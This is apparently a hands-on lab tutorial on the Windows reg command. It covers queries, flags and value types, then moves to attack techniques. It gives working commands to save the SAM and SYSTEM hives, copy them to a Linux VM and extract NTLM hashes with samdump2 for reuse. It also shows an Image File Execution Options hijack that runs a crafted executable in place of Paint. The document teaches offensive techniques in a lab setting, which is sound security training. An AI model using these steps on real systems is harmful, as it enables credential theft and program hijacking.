# The `reg` Command

![img](./images/reg-command.jpg)

# Ubuntu and Windows VM

# What is the `reg` command used for?

`reg.exe` is a built-in Windows command-line utility used to view, add, modify, delete, export, and import `Windows Registry keys` and `values` from scripts or the terminal. It works in both PowerShell and Command Prompt.

## What are Windows Registry keys?

Windows Registry keys work similarly to folders. They can also contain subkeys. Each key contains values stored in a `name–type–data` format.



Let's see the example and examine it.
Double-click the PowerShell icon and wait for the window to appear.

![img](./images/img1.png)

Then past this command inside:

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion" /v ProductName
```

![img](./images/img2-1.png)

### Breaking down this command

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion" /v ProductName
```

![img](./images/img3-1.png)

We can see that firstly after the `reg`, there is flag called `query`. This specific flag is used for reading a data. It is here because `reg` has enormous amount of actions it can perform. The available actions include:
- `reg query` — read a key or value.
- `reg add` — create or overwrite a key or value.
- `reg delete` — remove a key, subkey, or entries from the registry.
- `reg export` / `reg import` — dump a subtree to a .reg file, or load one back
- `reg save` / `reg load` — work directly with `hive` files.
- `reg copy`, `reg compare`, `reg restore` — the rest of the family.

> [!IMPORTANT]
>
> `Hive` — a top-level branch of the registry (`keys`, `subkeys`, and `values`) backed by a file on disk. Windows mounts these files at different times: it mounts the machine-wide hives—`SYSTEM`, `SOFTWARE`, `SAM`, and `SECURITY`—at boot and mounts each user's `NTUSER.DAT` when that user logs on.

![img](./images/img4-2.png)

Let's break down what we can see here. This is the path of our `value` that we would like to read. It consists of two things:

- `HKLM` (`HKEY_LOCAL_MACHINE`) -> one of the `root keys`. We can see it as one of the highest points in the root of a tree. Everything is below those `root keys`. The other registry root keys are `HKU`, `HKCU`, `HKCR`, and `HKCC`.
- `\SOFTWARE\Microsoft\Windows NT\CurrentVersion` -> the `subkey path`. Each backslash is one step deeper down the branch.

![img](./images/img4-4.png)

flag `/v ProductName` — the value you're asking for by name.

Besides this flag, more exists:
### Flag `/s` 

`/s` -> queries data recursively. What it means is that reg will retrieve everything beneath the provided path as our target.

### Flag `/f` 

`/f` does two unrelated jobs depending on the verb it rides on.

Role 1 — "`force`" — on supported commands that change things: `add`, `delete`, and `copy`.
Suppresses the confirmation prompt; the operation runs without asking. Takes no value, so it's a boolean flag.

Role 2 — "`find`" — on `query`.
Not force at all: `/f <pattern>` is the search string you're hunting for. It takes a value, so here it's an option, not a flag. Pairs with the modifiers below. `/s` adds recursive searching through subkeys; without `/s`, the search is limited to the specified key.

| Modifier | Effect |
| --- | --- |
| `/k` | Match key names only |
| `/d` | Match data only |
| `/c` | Case-sensitive |
| `/e` | Exact match |
| `/t` | Restrict to a value type |

With none of these, `/f` searches both names and data.

### Flag `/reg:32` and `/reg:64`

`/reg:64` -> forces the native view, 

`/reg:32` -> the redirected one.

The mechanism: `WOW64` and `registry redirection` -> `64-bit Windows` runs `32-bit` apps through a subsystem called `WOW64` ("Windows 32-bit on Windows 64-bit"). To prevent `32-bit` and `64-bit` software from conflicting, Windows maintains two separate views of parts of the registry — mainly `HKLM\SOFTWARE` and the `class registrations`. A 32-bit process writing to HKLM\SOFTWARE\... is silently redirected into the parallel `HKLM\SOFTWARE\WOW6432Node\... subtree`.

### Flag `/y`

`/y` -> overwrite the output file without asking.

### Flag `/z`

`/z` -> additionally to printing the name it prints the type of value.

For example:

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion" /z
```

Will print out this:

![img](./images/img5-1.png)

Let's focus here on just first three lines. Because of the `/z` command we are able to see the type of data that is stored there. 

`REG_SZ (1)` -> this type indicates that the data is a string (text)

`REG_DWORD (4)` -> this type on the other hand indicates that the data is an integer.

There are more types than those. Here there are:

| Code | Type | Description |
|------|------|-------------|
| 0 | REG_NONE | no defined type / raw bytes |
| 1 | REG_SZ | string (text) |
| 2 | REG_EXPAND_SZ | string with variables like %PATH% |
| 3 | REG_BINARY | raw binary data |
| 4 | REG_DWORD | 32-bit integer |
| 5 | REG_DWORD_BIG_ENDIAN | 32-bit integer, byte-order reversed |
| 6 | REG_LINK | symbolic link to another key |
| 7 | REG_MULTI_SZ | list of strings |
| 8 | REG_RESOURCE_LIST | hardware resource list |
| 9 | REG_FULL_RESOURCE_DESCRIPTOR | hardware resource descriptor |
| 10 | REG_RESOURCE_REQUIREMENTS_LIST | hardware resource requirements |
| 11 | REG_QWORD | 64-bit integer |



So to summarize the command.

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion" /v ProductName
```

It lets us read the current version of our operating system.

## What else is the `reg` command capable of?

With the vast possibilities of reg usage, both hackers and defenders can benefit. 

### Windows credentials dumping

Our plan is to copy the SAM database and SYSTEM files from the registry. Later on we gonna take the data and get the credentials out of it.

In order to do that we would need a program that will take the dump data, analyze it, and extract the credentials from it.

Let's open a Linux virtual machine and install the program we need.

### Linux VM

![img](./images/img6-1.png)

![img](./images/img7-1.png)

![img](./images/img8-1.png)

Paste this command

```bash
sudo apt update
sudo apt install samdump2
```

![img](./images/img9-1.png)

Cool. After a moment, `samdump2` should have finished downloading. Now we can focus on getting the `SAM database` and `SYSTEM files`.

### Windows VM

Paste these commands into Windows PowerShell. To run these commands, you will need administrator permissions.

```bash
reg save HKLM\SAM C:\Users\Administrator\Desktop\sam_dump && reg save HKLM\SYSTEM C:\Users\Administrator\Desktop\system_dump 
```

![img](./images/img10-1.png)

Amazing. Those commands read the `SAM database` and `SYSTEM files` and saved them as `sam_dump` and `system_dump` on the Desktop. Now let's transfer them to the Linux VM so we can use `samdump2` on them.



> [!IMPORTANT]
>
> It is crucial to check your own machine's `IP` address and change it in the command we will use. My own `IP` address is 10.10.242.40, but yours may be different. Change it to your own IP address.

![img](./images/img11-1.png)

Where you should change the IP:

```bash
scp C:\Users\Administrator\Desktop\sam_dump ubuntu@`< PLACE FOR YOUR UBUNTU IP >`:/home/ubuntu/Desktop &&
scp C:\Users\Administrator\Desktop\system_dump ubuntu@`< PLACE FOR YOUR UBUNTU IP >`:/home/ubuntu/Desktop
```

Paste these commands into the PowerShell terminal.

```bash
scp C:\Users\Administrator\Desktop\sam_dump ubuntu@10.10.242.40:/home/ubuntu/Desktop &&
scp C:\Users\Administrator\Desktop\system_dump ubuntu@10.10.242.40:/home/ubuntu/Desktop
```
> [!NOTE]
>
>You will be prompted with a question to answer yes or no. Answer `yes`.

![img](./images/img12-1.png)

We can verify that the command worked by checking the Linux VM and confirming that the copied files are present.

### Linux VM 

If both of the files were transferred, let's open the terminal.

![img](./images/img13-1.png)

Paste this command and run it in the terminal:

``` bash
samdump2 system_dump sam_dump 
```
As we can see, we succeeded in getting the NTLM hashes of users on the Windows machine.

![img](./images/img14-1.png)

We can reuse acquired NTLM hashes to authenticate to a different machine, as long as the hash is tied to a user account and password registered on that machine.


### Hijacking application with registry key.

It is possible to hijack a certain program so that it opens the program we provide. For example, an unsuspecting user might try to use Paint, but a malicious executable that we crafted opens instead.

Let's first create exe file that we will be using for hijacking.

Paste command underneath into PowerShell. It creates an `.exe` file on the Desktop.

![img](./images/img15-1.png)


``` powershell
$src = @'
using System;
using System.IO;
using System.Diagnostics;

class MakeNote {
    static void Main() {
        string desktop = Environment.GetFolderPath(Environment.SpecialFolder.Desktop);
        string file = Path.Combine(desktop, "note.txt");
        string text =
            "You got hacked!";
        File.WriteAllText(file, text);
        Process.Start("notepad.exe", "\"" + file + "\"");
    }
}
'@
$cs  = "$env:TEMP\MakeNote.cs"
$exe = "$([Environment]::GetFolderPath('Desktop'))\MakeNote.exe"
Set-Content -Path $cs -Value $src
& "$env:WINDIR\Microsoft.NET\Framework64\v4.0.30319\csc.exe" /nologo /target:winexe /out:$exe $cs
```

![img](./images/img16-1.png)

This `MakeNote.exe` file creates a note on the desktop. It then opens the note.

Now we will change the registry key with the `reg` command so that a user opens our `MakeNote.exe` instead of Paint.

Paste this into PowerShell:

``` powershell
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\mspaint.exe" /v Debugger /t REG_SZ /d "C:\Users\Administrator\Desktop\MakeNote.exe" /f
```

> [!IMPORTANT]
>
> IFEO (Image File Execution Options) -> registry key that Windows provides so you can attach per-program settings to an executable by name. For instance, we attached a `Debugger` value to the `mspaint.exe` subkey, with its data set to the path of your `MakeNote.exe`.
> 
> The `Debugger` value specifies a debugger or launch substitute that Windows starts when the named image is executed. It is not simply a value that replaces the original executable in place. In this example, Windows starts `MakeNote.exe` as the IFEO action for `mspaint.exe`.

![img](./images/img17-1.png)

Now our hijacking is ready. Let's see how it works. So in order to see it's devastating effects we need to open `paint`. 

![img](./images/img18-1.png)

![img](./images/img19-1.png)

It's working. We managed to hijack `paint` so we opened our own `note`

## Quick summary

As you can see, the `reg` command is a hugely powerful tool. The only thing that limits you here is your ideas about what you can do with it.


[Go back reading about startup registry injection](https://github.com/blackhillsinfosec/FreeLabFriday_Labs/blob/main/Decks/Green_Expansion_v2/V2Deck/PER/Startup_Registry_Injection.md)